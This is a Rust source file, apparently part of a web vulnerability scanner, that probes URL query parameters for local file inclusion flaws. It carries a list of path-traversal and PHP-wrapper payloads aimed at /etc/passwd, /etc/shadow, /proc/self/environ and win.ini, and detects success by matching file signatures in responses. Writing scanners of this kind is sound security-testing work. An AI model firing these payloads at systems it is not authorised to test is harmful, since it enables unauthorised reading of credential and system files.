use anyhow::Result;
use url::Url;

use crate::client::HttpClient;
use crate::output::{Finding, Severity};
use super::Scanner;

pub struct LfiScanner;

impl LfiScanner {
    pub fn new() -> Self {
        Self
    }
}

const LFI_PAYLOADS: &[(&str, &[&str])] = &[
    ("../../../etc/passwd", &["root:x:", "root:*:", "/bin/bash", "/bin/sh"]),
    ("....//....//....//etc/passwd", &["root:x:", "root:*:"]),
    ("..%2f..%2f..%2fetc%2fpasswd", &["root:x:", "root:*:"]),
    ("..%252f..%252f..%252fetc%252fpasswd", &["root:x:", "root:*:"]),
    ("/etc/passwd", &["root:x:", "root:*:"]),
    ("../../../etc/shadow", &["root:$", "root:!", "root:*:"]),
    ("..\\..\\..\\windows\\win.ini", &["[fonts]", "[extensions]"]),
    ("..%5c..%5c..%5cwindows%5cwin.ini", &["[fonts]"]),
    ("../../../proc/self/environ", &["PATH=", "HOME=", "USER="]),
    ("php://filter/convert.base64-encode/resource=index.php", &[]),
    ("php://input", &[]),
    ("file:///etc/passwd", &["root:x:", "root:*:"]),
];

const LFI_PARAM_NAMES: &[&str] = &[
    "file", "path", "page", "include", "template", "dir", "document",
    "folder", "root", "pg", "style", "pdf", "img", "doc", "filename",
    "cat", "action", "board", "date", "detail", "download", "prefix",
    "content", "layout", "mod", "conf", "lang", "locale",
];

#[async_trait::async_trait]
impl Scanner for LfiScanner {
    fn name(&self) -> &str {
        "lfi"
    }

    async fn scan(&self, client: &HttpClient, url: &str) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(_) => return Ok(findings),
        };

        let params: Vec<(String, String)> = parsed.query_pairs().map(|(k, v)| (k.to_string(), v.to_string())).collect();
        if params.is_empty() {
            return Ok(findings);
        }

        // Get baseline
        let baseline = match client.get(url).await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };

        for (param_name, _) in &params {
            let name_lower = param_name.to_lowercase();
            let is_interesting = LFI_PARAM_NAMES.iter().any(|p| name_lower.contains(p));
            if !is_interesting {
                continue;
            }

            for (payload, signatures) in LFI_PAYLOADS {
                let test_url = replace_param(url, param_name, payload);

                if let Ok(resp) = client.get(&test_url).await {
                    let status = resp.status().as_u16();
                    if let Ok(body) = resp.text().await {
                        for sig in *signatures {
                            if body.contains(sig) && !baseline.contains(sig) {
                                findings.push(Finding {
                                    finding_type: "lfi".to_string(),
                                    severity: Severity::Critical,
                                    url: test_url.clone(),
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(payload.to_string()),
                                    evidence: Some(format!("File content signature: {sig}")),
                                    status_code: Some(status),
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

fn replace_param(url: &str, param: &str, value: &str) -> String {
    if let Ok(mut parsed) = Url::parse(url) {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| {
                if k == param {
                    (k.to_string(), value.to_string())
                } else {
                    (k.to_string(), v.to_string())
                }
            })
            .collect();

        parsed.query_pairs_mut().clear();
        for (k, v) in pairs {
            parsed.query_pairs_mut().append_pair(&k, &v);
        }
        parsed.to_string()
    } else {
        url.to_string()
    }
}
